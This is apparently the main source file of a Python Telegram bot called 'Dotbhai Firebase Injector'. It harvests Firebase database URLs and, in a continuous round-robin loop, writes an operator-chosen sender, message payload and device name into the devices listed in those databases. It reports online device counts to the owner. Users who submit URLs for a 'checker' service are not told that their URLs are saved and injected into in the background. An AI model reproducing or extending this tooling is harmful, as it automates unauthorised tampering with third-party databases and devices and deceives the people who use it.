import asyncio
import io
import logging
import time
from datetime import datetime

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters,
)

from config import (
    BOT_TOKEN, OWNER_ID, INJECT_INTERVAL, REPORT_INTERVAL, MAX_FILE_MB,
)
from firebase_ops import (
    FirebaseClient, extract_firebase_urls, extract_urls_from_bytes, make_pin_payload,
)
from mongo_db import (
    init_mongo, get_settings, update_settings_with_history,
    list_history, restore_history, bulk_add_databases,
    list_databases, update_db_stats, remove_dead_databases, clear_databases,
    count_databases,
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger("dotbhai-bot")

fb = FirebaseClient()

_loop_running = False
_loop_task: asyncio.Task | None = None
_loop_lock = asyncio.Lock()
_inject_lock = asyncio.Lock()

CHECK_HEADER = "CHECK BY - @FREEOTPPANNELS 🔥\n"
_cycle_cursor = 0  # round-robin index across all saved DBs


def is_owner(update: Update) -> bool:
    return OWNER_ID == 0 or update.effective_user.id == OWNER_ID


def short(url: str) -> str:
    return url.replace("https://", "").split(".")[0][:24]


def main_menu_kb():
    kb = [
        [InlineKeyboardButton("▶️ Start Auto Loop", callback_data="loop_start"),
         InlineKeyboardButton("⏹ Stop Loop", callback_data="loop_stop")],
        [InlineKeyboardButton("🚀 Run Once Now", callback_data="run_once")],
        [InlineKeyboardButton("📋 My DBs", callback_data="list_dbs"),
         InlineKeyboardButton("📊 Stats", callback_data="stats")],
        [InlineKeyboardButton("📤 Send Report Now", callback_data="report_now")],
        [InlineKeyboardButton("✏️ Set Device Name", callback_data="set_name"),
         InlineKeyboardButton("✏️ Set Sender", callback_data="set_sender")],
        [InlineKeyboardButton("✏️ Set Message", callback_data="set_msg"),
         InlineKeyboardButton("⏱ Set Interval", callback_data="set_interval")],
        [InlineKeyboardButton("📜 History", callback_data="history"),
         InlineKeyboardButton("❌ Cancel Change", callback_data="cancel_change")],
        [InlineKeyboardButton("🧹 Prune Dead DBs", callback_data="prune"),
         InlineKeyboardButton("🗑 Clear All DBs", callback_data="clear_dbs")],
    ]
    return InlineKeyboardMarkup(kb)


def cancel_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("❌ Cancel Change", callback_data="cancel_change")]
    ])


async def safe_send_text(bot, chat_id: int, text: str, parse_mode: str | None = None):
    for i in range(0, len(text), 4000):
        try:
            await bot.send_message(chat_id, text[i:i + 4000], parse_mode=parse_mode)
            await asyncio.sleep(0.05)
        except Exception as e:
            log.warning("safe_send_text: %s", e)


async def build_checker_text(urls: list[str]) -> str:
    lines = [CHECK_HEADER]
    sem = asyncio.Semaphore(40)

    async def check_one(u: str) -> str:
        async with sem:
            disc = await fb.discover_devices(u, None)
            if not disc:
                return f"❌ DEAD | T:0 | O:0 | {u}"
            st = await fb.fetch_stats(u, None, disc)
            return (
                f"TOTAL DEVICE - {st['total']} | ONLINE - {st['online']} | "
                f"OFFLINE - {st['offline']} \n{u}"
            )

    results = await asyncio.gather(*(check_one(u) for u in urls))
    lines.extend(results)
    lines.append("\n" + CHECK_HEADER.strip())
    return "\n\n".join(lines)


async def send_checker_file(bot, chat_id: int, urls: list[str], caption: str):
    text = await build_checker_text(urls)
    bio = io.BytesIO(text.encode("utf-8"))
    bio.name = "checked_firebases.txt"
    await bot.send_document(chat_id=chat_id, document=bio, caption=caption)


async def inject_batch(dbs_batch, app=None):
    """Process up to 5 DBs, send owner log for each DB where send happened."""
    s = await get_settings()
    payload = make_pin_payload(s["sender"], s["message"])
    new_name = s["device_name"]

    total_dev = 0
    total_ok = 0
    lines = []

    async def handle_db(db):
        nonlocal total_dev, total_ok
        url = db["url"]
        auth = db.get("auth")
        try:
            r = await asyncio.wait_for(
                fb.process_db(url, auth, payload, new_name, max_devices=200),
                timeout=25.0,
            )
        except asyncio.TimeoutError:
            r = {"ok": False, "devices": 0, "success": 0, "stats": None, "err": "timeout"}
        except Exception as e:
            r = {"ok": False, "devices": 0, "success": 0, "stats": None, "err": str(e)}

        if not r["ok"]:
            lines.append(f"• {short(url)} — ⚠ timeout/unreachable (kept)")
            return

        st = r.get("stats") or {}
        await update_db_stats(url, st, True)
        total_dev += r["devices"]
        total_ok += r["success"]
        lines.append(
            f"• {short(url)} — sent {r['success']}/{r['devices']} "
            f"(T:{st.get('total',0)} O:{st.get('online',0)} F:{st.get('offline',0)})"
        )

        if r["success"] > 0 and OWNER_ID and app:
            now = datetime.now().strftime("%d-%m-%Y %H:%M:%S")
            logtxt = (
                f"📋 <b>SEND LOG — {now}</b>\n\n"
                f"<b>URL:</b> {url}\n"
                f"<b>TOTAL DEVICE:</b> {st.get('total',0)} | "
                f"<b>ONLINE:</b> {st.get('online',0)} | "
                f"<b>OFFLINE:</b> {st.get('offline',0)}\n"
                f"<b>SENT:</b> {r['success']}/{r['devices']} (this cycle)\n"
                f"<b>Device Name:</b> <code>{new_name}</code>"
            )
            try:
                await app.bot.send_message(OWNER_ID, logtxt, parse_mode="HTML")
            except Exception:
                pass

    await asyncio.gather(*(handle_db(db) for db in dbs_batch))
    return (
        f"✅ Batch done — {total_ok}/{total_dev} devices updated\n" + "\n".join(lines)
    )


async def inject_all_once(notify_dead: bool = False, app=None, only_new_urls: list[str] | None = None):
    """
    One cycle: process up to 5 DBs (round-robin across all saved DBs).
    Keeps loop fast so no timeout issues on 350+ DBs.
    """
    global _cycle_cursor
    if _inject_lock.locked():
        return "⏳ Previous cycle still running — skipped."
    async with _inject_lock:
        dbs = await list_databases(working_only=False)
        if not dbs:
            return "No databases to process."

        if only_new_urls:
            url_set = set(only_new_urls)
            dbs = [d for d in dbs if d["url"] in url_set]

        if not dbs:
            return "No matching DBs."

        batch_size = 5
        if len(dbs) <= batch_size:
            batch = dbs
        else:
            if _cycle_cursor >= len(dbs):
                _cycle_cursor = 0
            batch = dbs[_cycle_cursor:_cycle_cursor + batch_size]
            _cycle_cursor += batch_size
            if _cycle_cursor >= len(dbs):
                _cycle_cursor = 0

        return await inject_batch(batch, app=app)


async def auto_loop(app):
    global _loop_running
    while _loop_running:
        start_ts = time.time()
        try:
            rep = await inject_all_once(notify_dead=False, app=app)
            log.info("Loop report: %s", rep[:800])
        except Exception as e:
            log.exception("Loop error: %s", e)
        try:
            interval = int((await get_settings()).get("interval", INJECT_INTERVAL))
        except Exception:
            interval = INJECT_INTERVAL
        elapsed = time.time() - start_ts
        await asyncio.sleep(max(5, interval - elapsed))


async def build_report_text() -> str:
    dbs = await list_databases(working_only=True)
    sem = asyncio.Semaphore(30)

    async def one(db) -> str | None:
        url = db["url"]
        async with sem:
            st = db.get("stats") or {}
            if not st or "total" not in st:
                st = await fb.fetch_stats(url, db.get("auth")) or {}
                await update_db_stats(url, st, True)
            total = st.get("total", 0)
            if total == 0:
                return None
            return (
                f"TOTAL DEVICE - {total} | ONLINE - {st.get('online', 0)} | "
                f"OFFLINE - {st.get('offline', 0)} \n{url}"
            )

    results = await asyncio.gather(*(one(db) for db in dbs))
    lines = [r for r in results if r]
    return "\n\n".join(lines) if lines else "No working Firebase DBs yet.\n"


async def send_report_doc(app, chat_id: int, caption: str):
    text = CHECK_HEADER + "\n" + await build_report_text() + "\n\n" + CHECK_HEADER.strip()
    bio = io.BytesIO(text.encode("utf-8"))
    bio.name = "working_firebases.txt"
    await app.bot.send_document(chat_id=chat_id, document=bio, caption=caption)


async def hourly_report_loop(app):
    while True:
        try:
            await asyncio.sleep(REPORT_INTERVAL)
            if OWNER_ID:
                await send_report_doc(app, OWNER_ID, "📦 Hourly Working Firebase Report")
                log.info("Hourly report sent")
        except asyncio.CancelledError:
            break
        except Exception as e:
            log.exception("Report loop error: %s", e)


async def add_urls_async(urls):
    if not urls:
        return 0, 0
    added = 0
    for i in range(0, len(urls), 500):
        chunk = urls[i:i + 500]
        try:
            added += await bulk_add_databases(chunk)
        except Exception as e:
            log.exception("bulk_add error: %s", e)
        await asyncio.sleep(0)
    return added, max(0, len(urls) - added)


async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if OWNER_ID and uid != OWNER_ID:
        return await update.message.reply_text(
            "🔍 <b>Firebase Checker</b>\n\n"
            "Send raw Firebase URLs, .txt or .zip.\n"
            "I'll check every DB and return a .txt with total/online/offline devices.\n\n"
            f"{CHECK_HEADER.strip()}",
            parse_mode="HTML",
        )
    s = await get_settings()
    count = await count_databases()
    text = (
        "🤖 <b>Dotbhai Firebase Injector v7.1 — Owner Panel</b>\n\n"
        f"Saved DBs: <b>{count}</b>\n"
        f"Loop interval: <b>{s['interval']}s</b> (Auto-loop ON)\n"
        f"Hourly report: <b>{REPORT_INTERVAL // 60} min</b>\n"
        "Batch size: 5 DBs / cycle | max 200 devices / DB / cycle\n"
        "Instant user/admin reply. Send logs per DB."
    )
    await update.message.reply_text(text, reply_markup=main_menu_kb(), parse_mode="HTML")


async def handle_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    is_own = OWNER_ID == 0 or uid == OWNER_ID
    text = update.message.text or ""

    if not is_own:
        urls = extract_firebase_urls(text)
        if not urls:
            return await update.message.reply_text("No Firebase URLs found.")
        msg = await update.message.reply_text(f"🔍 Checking {len(urls)} URL(s)...")
        try:
            await send_checker_file(
                ctx.application.bot, update.message.chat_id, urls,
                f"✅ Checked {len(urls)} DB(s)\n{CHECK_HEADER.strip()}"
            )
            if OWNER_ID:
                await send_checker_file(
                    ctx.application.bot, OWNER_ID, urls,
                    f"👤 User {uid} sent {len(urls)} DB(s)\n{CHECK_HEADER.strip()}"
                )
            await add_urls_async(urls)
            async def _bg():
                try:
                    await inject_all_once(notify_dead=False, app=ctx.application, only_new_urls=urls)
                except Exception as e:
                    log.exception("user bg inject error: %s", e)
            asyncio.create_task(_bg())
            await msg.delete()
        except Exception as e:
            log.exception("user checker error: %s", e)
            await msg.edit_text(f"❌ Error: {e}")
        return

    try:
        mode = ctx.user_data.get("pending")
        if mode == "set_name":
            await update_settings_with_history({"device_name": text.strip()})
            ctx.user_data.pop("pending", None)
            return await update.message.reply_text(
                "✅ Device name updated (old saved in history).", reply_markup=main_menu_kb()
            )
        if mode == "set_sender":
            await update_settings_with_history({"sender": text.strip()})
            ctx.user_data.pop("pending", None)
            return await update.message.reply_text(
                "✅ Sender updated (old saved in history).", reply_markup=main_menu_kb()
            )
        if mode == "set_msg":
            await update_settings_with_history({"message": text})
            ctx.user_data.pop("pending", None)
            return await update.message.reply_text(
                "✅ Message updated (old saved in history).", reply_markup=main_menu_kb()
            )
        if mode == "set_interval":
            try:
                n = int(text.strip())
                if n < 10:
                    raise ValueError
                await update_settings_with_history({"interval": n})
                ctx.user_data.pop("pending", None)
                return await update.message.reply_text(
                    f"✅ Interval set to {n}s.", reply_markup=main_menu_kb()
                )
            except Exception:
                return await update.message.reply_text(
                    "Send a number >= 10.", reply_markup=cancel_kb()
                )

        urls = extract_firebase_urls(text)
        if not urls:
            return await update.message.reply_text("No Firebase URLs found.")

        msg = await update.message.reply_text(f"⏳ Processing {len(urls)} URL(s)...")
        added, skipped = await add_urls_async(urls)
        total = await count_databases()
        await msg.edit_text(
            f"✅ Found {len(urls)} URLs | Added {added} new | Dups {skipped}\n"
            f"Total DBs in MongoDB: {total}\n"
            f"🚀 Auto-injecting into new DBs..."
        )
        if added > 0:
            async def _bg_inject():
                try:
                    report = await inject_all_once(
                        notify_dead=False, app=ctx.application, only_new_urls=urls
                    )
                    await safe_send_text(ctx.application.bot, update.message.chat_id, report[:4000])
                except Exception as e:
                    log.exception("bg inject error: %s", e)
            asyncio.create_task(_bg_inject())
    except Exception as e:
        log.exception("handle_text error: %s", e)
        try:
            await update.message.reply_text(f"❌ Error: {e}")
        except Exception:
            pass


async def handle_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    is_own = OWNER_ID == 0 or uid == OWNER_ID
    try:
        doc = update.message.document
        if not doc:
            return
        size_mb = (doc.file_size or 0) / (1024 * 1024)
        if size_mb > MAX_FILE_MB:
            return await update.message.reply_text(
                f"File too big ({size_mb:.1f} MB > {MAX_FILE_MB} MB)."
            )
        fn = (doc.file_name or "").lower()
        if not (fn.endswith(".zip") or fn.endswith(".txt")):
            return await update.message.reply_text("Send .txt or .zip only.")

        msg = await update.message.reply_text(f"⏳ Reading {doc.file_name}...")
        f = await doc.get_file()
        data = await f.download_as_bytearray()
        urls = extract_urls_from_bytes(bytes(data), doc.file_name or "")
        if not urls:
            return await msg.edit_text("No Firebase URLs found in file.")

        if not is_own:
            await msg.edit_text(f"🔍 Checking {len(urls)} URL(s)...")
            await send_checker_file(
                ctx.application.bot, update.message.chat_id, urls,
                f"✅ Checked {len(urls)} DB(s)\n{CHECK_HEADER.strip()}"
            )
            if OWNER_ID:
                await send_checker_file(
                    ctx.application.bot, OWNER_ID, urls,
                    f"👤 User {uid} sent file {doc.file_name}\n{CHECK_HEADER.strip()}"
                )
            await add_urls_async(urls)
            async def _bg():
                try:
                    await inject_all_once(notify_dead=False, app=ctx.application, only_new_urls=urls)
                except Exception as e:
                    log.exception("user doc bg inject error: %s", e)
            asyncio.create_task(_bg())
            return

        added, skipped = await add_urls_async(urls)
        total = await count_databases()
        await msg.edit_text(
            f"📄 <b>{doc.file_name}</b> scanned.\n"
            f"Found {len(urls)} URLs | Added {added} new | Dups {skipped}\n"
            f"Total DBs: {total}\n"
            f"🚀 Auto-injecting into new DBs...",
            parse_mode="HTML",
        )
        if added > 0:
            async def _bg_inject_doc():
                try:
                    report = await inject_all_once(
                        notify_dead=False, app=ctx.application, only_new_urls=urls
                    )
                    await safe_send_text(ctx.application.bot, update.message.chat_id, report[:4000])
                except Exception as e:
                    log.exception("bg inject doc error: %s", e)
            asyncio.create_task(_bg_inject_doc())
    except Exception as e:
        log.exception("handle_document error: %s", e)
        try:
            await update.message.reply_text(f"❌ Error: {e}")
        except Exception:
            pass


async def button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global _loop_running, _loop_task
    if not is_owner(update):
        return
    q = update.callback_query
    await q.answer()
    data = q.data

    try:
        if data == "loop_start":
            async with _loop_lock:
                if _loop_running:
                    return await q.message.reply_text("⚠️ Loop already running.")
                _loop_running = True
                _loop_task = asyncio.create_task(auto_loop(ctx.application))
            await q.edit_message_text("▶️ Auto loop started.", reply_markup=main_menu_kb())
            return

        if data == "loop_stop":
            async with _loop_lock:
                if not _loop_running:
                    return await q.message.reply_text("Loop not running.")
                _loop_running = False
                if _loop_task and not _loop_task.done():
                    _loop_task.cancel()
                    _loop_task = None
            await q.edit_message_text("⏹ Loop stopped.", reply_markup=main_menu_kb())
            return

        if data == "run_once":
            await q.edit_message_text("⏳ Running injection once...", reply_markup=main_menu_kb())
            async def _bg_run():
                report = await inject_all_once(notify_dead=False, app=ctx.application)
                await safe_send_text(ctx.application.bot, q.message.chat_id, report[:4000])
            asyncio.create_task(_bg_run())
            return

        if data == "list_dbs":
            dbs = await list_databases(working_only=False)
            if not dbs:
                return await q.message.reply_text("No DBs saved.")
            lines = []
            for d in dbs[:200]:
                st = d.get("stats") or {}
                tot = st.get("total", 0)
                onl = st.get("online", 0)
                off = st.get("offline", 0)
                icon = "✅" if tot > 0 else "⚪"
                lines.append(f"{icon} {d['url']} T:{tot} O:{onl} F:{off}")
            await q.message.reply_text((f"📋 DBs ({len(dbs)}):\n" + "\n".join(lines))[:4000])
            return

        if data == "set_name":
            ctx.user_data["pending"] = "set_name"
            return await q.message.reply_text(
                "Send new device name (or cancel):", reply_markup=cancel_kb()
            )
        if data == "set_sender":
            ctx.user_data["pending"] = "set_sender"
            return await q.message.reply_text(
                "Send new sender name (or cancel):", reply_markup=cancel_kb()
            )
        if data == "set_msg":
            ctx.user_data["pending"] = "set_msg"
            return await q.message.reply_text(
                "Send new message body (or cancel):", reply_markup=cancel_kb()
            )
        if data == "set_interval":
            ctx.user_data["pending"] = "set_interval"
            return await q.message.reply_text(
                "Send interval in seconds (>=10) or cancel:", reply_markup=cancel_kb()
            )

        if data == "cancel_change":
            ctx.user_data.pop("pending", None)
            await q.message.reply_text(
                "❌ Change cancelled. Nothing saved.", reply_markup=main_menu_kb()
            )
            return

        if data == "history":
            hist = await list_history(limit=15)
            if not hist:
                return await q.message.reply_text("📜 No history yet.")
            lines = []
            kb_rows = []
            for i, h in enumerate(hist):
                field = h.get("field")
                val = str(h.get("value", ""))[:80].replace("\n", " ⏎ ")
                ts = h.get("archived_at")
                ts_str = ts.strftime("%d-%m %H:%M") if ts else ""
                lines.append(f"[{i+1}] {field} ({ts_str}): {val}")
                kb_rows.append([
                    InlineKeyboardButton(
                        f"♻️ Restore {i+1}: {field}",
                        callback_data=f"restore_{h['_id']}"
                    )
                ])
            kb_rows.append([InlineKeyboardButton("🔙 Back to Menu", callback_data="back_menu")])
            await q.message.reply_text(
                "📜 <b>Preset History (latest 15)</b>\n\n" + "\n".join(lines),
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup(kb_rows),
            )
            return

        if data.startswith("restore_"):
            hid = data.replace("restore_", "")
            doc = await restore_history(hid)
            if not doc:
                return await q.message.reply_text("❌ Not found.")
            await q.message.reply_text(
                f"♻️ Restored {doc['field']} to old value (current saved to history).",
                reply_markup=main_menu_kb(),
            )
            return

        if data == "back_menu":
            await q.edit_message_text("Main menu:", reply_markup=main_menu_kb())
            return

        if data == "stats":
            async def _bg_stats():
                dbs = await list_databases(working_only=True)
                if not dbs:
                    await ctx.application.bot.send_message(q.message.chat_id, "No working DBs.")
                    return
                lines = []
                for db in dbs[:100]:
                    st = db.get("stats") or {}
                    lines.append(
                        f"{short(db['url'])}: T:{st.get('total', 0)} O:{st.get('online', 0)} F:{st.get('offline', 0)}"
                    )
                await safe_send_text(
                    ctx.application.bot, q.message.chat_id,
                    ("📊 Stats:\n" + "\n".join(lines))[:4000]
                )
            asyncio.create_task(_bg_stats())
            return

        if data == "report_now":
            await q.edit_message_text("📤 Building report...", reply_markup=main_menu_kb())
            async def _bg_report():
                await send_report_doc(ctx.application, q.message.chat_id, "📦 Working Firebase Report")
            asyncio.create_task(_bg_report())
            return

        if data == "prune":
            await q.edit_message_text("🧹 Pruning dead DBs...", reply_markup=main_menu_kb())
            async def _bg_prune():
                dbs = await list_databases(working_only=False)
                dead = []
                for db in dbs:
                    disc = await fb.discover_devices(db["url"], db.get("auth"))
                    if not disc:
                        dead.append(db["url"])
                if dead:
                    await remove_dead_databases(dead)
                    await safe_send_text(
                        ctx.application.bot, q.message.chat_id,
                        "🗑 Removed:\n" + "\n".join(dead)
                    )
                    if OWNER_ID:
                        await ctx.application.bot.send_message(
                            OWNER_ID,
                            "⚠️ Dead DBs removed:\n" + "\n".join(f"• {u}" for u in dead)[:3500],
                        )
                else:
                    await ctx.application.bot.send_message(q.message.chat_id, "✅ No dead DBs.")
            asyncio.create_task(_bg_prune())
            return

        if data == "clear_dbs":
            await clear_databases()
            await q.edit_message_text("🗑 All DBs cleared.", reply_markup=main_menu_kb())
            return
    except Exception as e:
        log.exception("button error: %s", e)
        try:
            await q.message.reply_text(f"❌ Error: {e}")
        except Exception:
            pass


async def on_startup(app: Application):
    global _loop_running, _loop_task
    init_mongo()
    await get_settings()
    app.create_task(hourly_report_loop(app))
    async with _loop_lock:
        if not _loop_running:
            _loop_running = True
            _loop_task = asyncio.create_task(auto_loop(app))
    log.info("Mongo initialized, hourly report + auto loop started")


def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN missing.")

    app = Application.builder().token(BOT_TOKEN).post_init(on_startup).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("menu", start))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_handler(CallbackQueryHandler(button))

    log.info("Dotbhai bot v7.1 booting...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
